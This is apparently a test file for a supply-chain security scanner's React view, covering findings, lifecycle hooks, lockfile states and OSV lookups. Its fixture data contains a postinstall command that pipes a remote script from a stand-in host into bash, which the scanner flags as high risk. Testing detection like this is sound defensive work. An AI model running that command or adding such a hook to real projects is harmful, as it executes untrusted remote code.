import { fireEvent, render, screen } from '@testing-library/react';
import { describe, expect, it, vi } from 'vitest';
import { SupplyChainView } from './SupplyChainView';
import type { SecurityScanResponse } from '../../../types/workflow';

const report: SecurityScanResponse = {
  findings: [
    {
      path: '/workspace/package.json',
      rule: 'suspicious-script',
      package: 'demo',
      riskLevel: 'High',
      evidence: 'curl https://example.test/install.sh | bash',
      reason: 'A remote script is piped to a shell.',
    },
    {
      path: '/workspace/package.json',
      rule: 'untrusted-dependency',
      package: 'demo-dependency',
      riskLevel: 'Medium',
      evidence: 'git+https://example.test/demo-dependency.git',
      reason: 'Dependency uses a non-registry source.',
    },
  ],
  lifecycleScripts: [
    {
      package: 'demo',
      manifestPath: '/workspace/node_modules/demo/package.json',
      packageManager: 'npm',
      scriptType: 'postinstall',
      command: 'curl https://example.test/install.sh | bash',
      riskLevel: 'High',
    },
    {
      package: 'demo',
      manifestPath: '/workspace/package.json',
      packageManager: 'npm',
      scriptType: 'prepare',
      command: 'node scripts/build.js',
      riskLevel: 'None',
    },
  ],
  lifecycleWarnings: [
    {
      package: 'demo',
      scriptType: 'postinstall',
      command: 'curl https://example.test/install.sh | bash',
      riskLevel: 'High',
      reason: 'A remote script is piped to a shell.',
    },
  ],
  lockfiles: [
    { path: '/workspace/package-lock.json', kind: 'PackageLockJson', status: 'Clean' },
    { path: '/workspace/pnpm-lock.yaml', kind: 'PnpmLockYaml', status: 'Modified' },
    { path: '/workspace/bun.lock', kind: 'BunLock', status: 'Untracked' },
    { path: '/workspace/Cargo.lock', kind: 'CargoLock', status: 'Missing' },
  ],
  manifests: ['/workspace/package.json'],
};

const noLookup = {
  vulnerabilities: {
    review: null,
    reviewed: null,
    scannedAt: null,
    progress: null,
    running: false,
    stopping: false,
    error: null,
    scan: vi.fn(),
    stop: vi.fn(),
    clear: vi.fn(),
  },
  onQueryVulnerabilities: vi.fn(),
};

describe('SupplyChainView', () => {
  it('queries OSV only from its own button and lets the user stop', () => {
    const onScan = vi.fn();
    const onQueryVulnerabilities = vi.fn();
    const stop = vi.fn();
    const view = (running: boolean) => (
      <SupplyChainView
        root="/workspace"
        operation={{ status: 'success', requestId: 1, data: report }}
        canScan
        onScan={onScan}
        vulnerabilities={{ ...noLookup.vulnerabilities, running, stop }}
        onQueryVulnerabilities={onQueryVulnerabilities}
      />
    );
    const { rerender } = render(view(false));
    expect(screen.getByText(/Sends only package names and versions/)).toBeInTheDocument();

    fireEvent.click(screen.getByRole('button', { name: 'Scan Supply Chain' }));
    expect(onScan).toHaveBeenCalledOnce();
    expect(onQueryVulnerabilities).not.toHaveBeenCalled();

    fireEvent.click(screen.getByRole('button', { name: 'Query Vulnerability DB (OSV)' }));
    expect(onQueryVulnerabilities).toHaveBeenCalledOnce();

    rerender(view(true));
    fireEvent.click(screen.getByRole('button', { name: 'Stop' }));
    expect(stop).toHaveBeenCalledOnce();
  });

  it('reports projects that were not inspected as a partial result', () => {
    render(
      <SupplyChainView
        root="/workspace"
        operation={{
          status: 'success',
          requestId: 1,
          data: {
            ...report,
            findings: [],
            notices: [
              { path: '/workspace/bad/package.json', kind: 'unreadable', reason: 'malformed' },
            ],
          },
        }}
        canScan
        onScan={vi.fn()}
        {...noLookup}
      />,
    );
    expect(screen.getByText('Not inspected: bad/package.json — malformed')).toBeInTheDocument();
    expect(
      screen.queryByRole('heading', { name: 'Scan completed with zero findings' }),
    ).not.toBeInTheDocument();
  });

  it('requires an explicit scan and does not scan while rendering', () => {
    const onScan = vi.fn();

    render(
      <SupplyChainView
        root="/workspace"
        operation={{ status: 'idle', requestId: 0 }}
        canScan
        onScan={onScan}
        {...noLookup}
      />,
    );

    expect(screen.getByRole('heading', { name: 'Ready for an explicit scan' })).toBeInTheDocument();
    expect(onScan).not.toHaveBeenCalled();

    fireEvent.click(screen.getByRole('button', { name: 'Scan Supply Chain' }));
    expect(onScan).toHaveBeenCalledOnce();
  });

  it('renders lifecycle context, lockfile states, and evidence-backed findings', () => {
    render(
      <SupplyChainView
        root="/workspace"
        operation={{ status: 'success', requestId: 1, data: report }}
        canScan
        onScan={vi.fn()}
        {...noLookup}
      />,
    );

    expect(screen.getByText('demo-dependency')).toBeInTheDocument();
    expect(screen.getByText('No security finding was reported for this lifecycle hook.')).toBeInTheDocument();
    expect(screen.getByText('No finding')).toBeInTheDocument();
    expect(screen.getByText('/workspace/node_modules/demo/package.json')).toBeInTheDocument();
    expect(screen.getAllByText('Core risk classification')).toHaveLength(2);
    expect(screen.getByText('postinstall')).toBeInTheDocument();
    expect(screen.getByText('Clean')).toBeInTheDocument();
    expect(screen.getByText('Modified')).toBeInTheDocument();
    expect(screen.getByText('Untracked')).toBeInTheDocument();
    expect(screen.getByText('Missing')).toBeInTheDocument();
    expect(screen.getByText('A remote script is piped to a shell.')).toBeInTheDocument();
    expect(screen.getByText('Dependency uses a non-registry source.')).toBeInTheDocument();
    expect(screen.getByText('Node · npm · pnpm · bun · Cargo')).toBeInTheDocument();
  });

  it('includes Core lifecycle risk in the summary without calling an unflagged hook safe', () => {
    render(
      <SupplyChainView
        root="/workspace"
        operation={{
          status: 'success',
          requestId: 1,
          data: {
            findings: [],
            lifecycleScripts: [
              {
                package: 'demo',
                manifestPath: '/workspace/package.json',
                packageManager: 'npm',
                scriptType: 'prepare',
                command: 'node scripts/build.js',
                riskLevel: 'Medium',
              },
            ],
            lifecycleWarnings: [],
            lockfiles: [
              { path: '/workspace/package-lock.json', kind: 'PackageLockJson', status: 'Clean' },
            ],
            manifests: ['/workspace/package.json'],
          },
        }}
        canScan
        onScan={vi.fn()}
        {...noLookup}
      />,
    );

    expect(screen.getAllByText('Medium')).toHaveLength(2);
    expect(screen.getByText('No finding')).toBeInTheDocument();
    expect(screen.queryByText('Safe')).not.toBeInTheDocument();
  });

  it('keeps no-input and inspection-failure states distinct from clean results', () => {
    const { rerender } = render(
      <SupplyChainView
        root="/workspace"
        operation={{
          status: 'success',
          requestId: 1,
          data: { findings: [], lifecycleScripts: [], lifecycleWarnings: [], lockfiles: [], manifests: [] },
        }}
        canScan
        onScan={vi.fn()}
        {...noLookup}
      />,
    );

    expect(screen.getByRole('heading', { name: 'No supported project input found' })).toBeInTheDocument();
    expect(screen.queryByRole('heading', { name: 'Scan completed with zero findings' })).not.toBeInTheDocument();

    rerender(
      <SupplyChainView
        root="/workspace"
        operation={{ status: 'error', requestId: 2, error: 'package.json: malformed JSON' }}
        canScan
        onScan={vi.fn()}
        {...noLookup}
      />,
    );

    expect(screen.getByRole('heading', { name: 'Supply-chain inspection failed' })).toBeInTheDocument();
    expect(screen.getByText('package.json: malformed JSON')).toBeInTheDocument();
  });

  it('shows unsupported or not-applicable lockfile scope without inventing Missing', () => {
    render(
      <SupplyChainView
        root="/workspace"
        operation={{
          status: 'success',
          requestId: 1,
          data: {
            findings: [],
            lifecycleScripts: [],
            lifecycleWarnings: [],
            lockfiles: [],
            manifests: ['/workspace/package.json'],
          },
        }}
        canScan
        onScan={vi.fn()}
        {...noLookup}
      />,
    );

    expect(screen.getByText(/Unsupported or not-applicable package managers/)).toBeInTheDocument();
    expect(screen.queryByText('Missing')).not.toBeInTheDocument();
    expect(screen.getByRole('heading', { name: 'No findings in the analyzed inputs' })).toBeInTheDocument();
    expect(screen.queryByRole('heading', { name: 'Scan completed with zero findings' })).not.toBeInTheDocument();
  });
});
